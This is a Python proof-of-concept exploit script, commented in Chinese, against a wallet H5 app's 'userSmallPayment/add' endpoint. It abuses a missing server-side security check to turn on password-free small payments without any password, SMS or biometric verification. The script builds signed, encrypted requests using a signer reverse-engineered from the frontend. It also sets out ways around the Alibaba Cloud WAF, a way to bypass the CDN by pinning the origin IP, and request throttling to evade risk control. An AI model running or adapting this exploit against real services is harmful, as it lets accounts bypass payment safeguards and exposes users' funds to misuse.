#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
EB 类钱包 H5 —— userSmallPayment/add 缺失服务端二次安全校验 PoC

漏洞：POST /user/userSmallPayment/v1/u/add 只校验会话/字段，不校验调用方是否
      真的通过 security/check（安全校验项），也不要求登录密码/资金密码/短信/生物特征。
效果：未实名、无资金密码、零余额账号一次 add 即把 userSmallPaymentStatus
      由 false 改成 true，限额 3000/笔、15000/日；不铸币（id 仍 null，余额不变）。

依赖：
  - node 签名器 mkreq2.mjs：输入 case json（path/logical body/ts/token...），输出
    {enc_path, body(密文), headers:{dt-client-key,dt-sign,dt-timestamp,dt-nonce}}
    以及 dec.mjs：解密响应体。签名器需从目标前端逆向得到（UrlCrypto2/BodyCrypto2
    + dt-* 头），不同项目不同，本文不内置密钥。
  - 一份能过阿里云 WAF 的 cookie（含 acw_sc__v3）；可选 --resolve 钉源站 IP。

示例 case（逻辑明文，交给签名器，不要手工拼密文）：
  details        : path=/user/userSmallPayment/v1/u/details      body={}
  add            : path=/user/userSmallPayment/v1/u/add          body={"amount":"1","userSmallPaymentType":"1"}
  use/check      : path=/user/userSmallPayment/v1/u/use/check    body={"amount":"1","userSmallPaymentType":"6","coinType":1}
  use/check/new  : path=/user/userSmallPayment/v1/u/use/check/new body={"amount":"1","userSmallPaymentType":"6","coinType":1}
  security/check : path=/user/userSmallPayment/v1/u/security/check body={"list":[]}

判据：
  1) add  → {"code":2000,"data":true,"msg":"成功"}
  2) details 的 userSmallPaymentStatus: false -> true，id 仍为 null
  3) use/check、use/check/new 同参 data: false -> true（add 前必须取过 false 基线）
  4) 阴性对照 security/check {"list":[]} -> {"code":4002,"msg":"安全验证不能为空"}
  5) getBalance 前后一致（EB/USDT 不变）=> 属二次校验缺失，不是余额铸造
"""
import argparse, json, os, subprocess, sys, time

CASES = [
    # tag,           path,                                             logical body,                                                      note
    ("S1_details_before", "/user/userSmallPayment/v1/u/details",        {},                                                                "基线"),
    ("S2_balance_before", "/eb-web-api/asset/v1/u/getBalance",          {},                                                                "零余额基线"),
    ("A4_add",            "/user/userSmallPayment/v1/u/add",            {"amount": "1", "userSmallPaymentType": "1"},                      "关键：前面不发 security/check"),
    ("A5_details_after",  "/user/userSmallPayment/v1/u/details",        {},                                                                "状态是否落库"),
    ("B1_use_check",      "/user/userSmallPayment/v1/u/use/check",      {"amount": "1", "userSmallPaymentType": "6", "coinType": 1},       "客户端免密判断"),
    ("B2_use_check_new",  "/user/userSmallPayment/v1/u/use/check/new",  {"amount": "1", "userSmallPaymentType": "6", "coinType": 1},       "新版判断"),
    ("C1_security_empty", "/user/userSmallPayment/v1/u/security/check", {"list": []},                                                      "阴性对照：门是真的"),
    ("C2_details_final",  "/user/userSmallPayment/v1/u/details",        {},                                                                "状态保持"),
]

HDR_BASE = {
    "Accept": "application/json", "content-type": "application/json",
    "dt-encrypt-version": "5", "url-version": "v1", "dt-encrypted": "true",
    "dt-gzipped": "true", "dt_signed": "true", "QHUJK": "1",
    "lang": "ZH_CN", "Accept-Language": "zh-Hans-US;q=1.0, en-US;q=0.9",
}

def run_case(tag, path, body, note, a, cookie):
    spec = {"tag": tag, "path": path, "body": body,
            "token": a.token, "ts": int(time.time() * 1000)}
    sp = os.path.join(a.workdir, tag + ".spec.json")
    open(sp, "w").write(json.dumps(spec, ensure_ascii=False))
    pr = subprocess.run(["node", a.signer, sp], capture_output=True, text=True)
    if pr.returncode != 0 or not pr.stdout.strip().startswith("{"):
        print("[SKIP]", tag, "signer failed:", (pr.stderr or pr.stdout)[:300])
        return None
    o = json.loads(pr.stdout)

    hdrs = dict(HDR_BASE)
    hdrs.update({
        "dt-client-key": o["headers"]["dt-client-key"],
        "dt-sign": o["headers"]["dt-sign"],
        "dt-timestamp": o["headers"]["dt-timestamp"],
        "dt-nonce": o["headers"]["dt-nonce"],
        "x-original-path": path,          # 明文 path 给服务端做签名校验，不能填 enc_path
        "Origin": "https://" + a.host, "Referer": "https://" + a.host + "/",
    })
    if cookie:
        hdrs["Cookie"] = cookie
    url = "https://%s%s" % (a.host, o["enc_path"])
    cmd = ["curl", "-skS", "--path-as-is", "--noproxy", "*", "--max-time", "30",
           "-A", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                 "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
           "-X", "POST", "--data-binary", o["body"], url,
           "-w", "\n%{http_code}"]
    if a.resolve_ip:
        cmd += ["--resolve", "%s:443:%s" % (a.host, a.resolve_ip)]
    for k, v in hdrs.items():
        cmd += ["-H", "%s: %s" % (k, v)]
    r = subprocess.run(cmd, capture_output=True, text=True)
    raw = r.stdout.rsplit("\n", 1)
    text = raw[0]
    if "aliyun_waf_aa" in text:
        print("[WAF]", tag, "挑战页 -> 先更新 acw_sc__v3 cookie")
        return None
    dec = text if text.lstrip().startswith("{") else None
    if dec is None:                       # 响应体也被加密时走 dec.mjs
        tmp = os.path.join(a.workdir, tag + ".resp")
        open(tmp, "w").write(text)
        dr = subprocess.run(["node", a.dec, tmp], capture_output=True, text=True)
        dec = (dr.stdout or "").strip() or text[:400]
    print("[%s] %s  -> %s" % (tag, note, dec[:700]))
    return dec

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--signer", required=True, help="mkreq2.mjs 路径")
    ap.add_argument("--dec", required=True, help="dec.mjs 路径")
    ap.add_argument("--token", required=True, help="信封顶层 token=ASDF$...")
    ap.add_argument("--cookie-file", default="ck.txt")
    ap.add_argument("--resolve-ip", default="", help="可选：钉源站 IP，避开 CDN")
    ap.add_argument("--workdir", default=".")
    a = ap.parse_args()
    cookie = ""
    if os.path.exists(a.cookie_file):
        cookie = open(a.cookie_file).read().strip()
    os.makedirs(a.workdir, exist_ok=True)
    for tag, path, body, note in CASES:
        run_case(tag, path, body, note, a, cookie)
        time.sleep(6.0)                   # 一条一次，避免风控

if __name__ == "__main__":
    sys.exit(main())
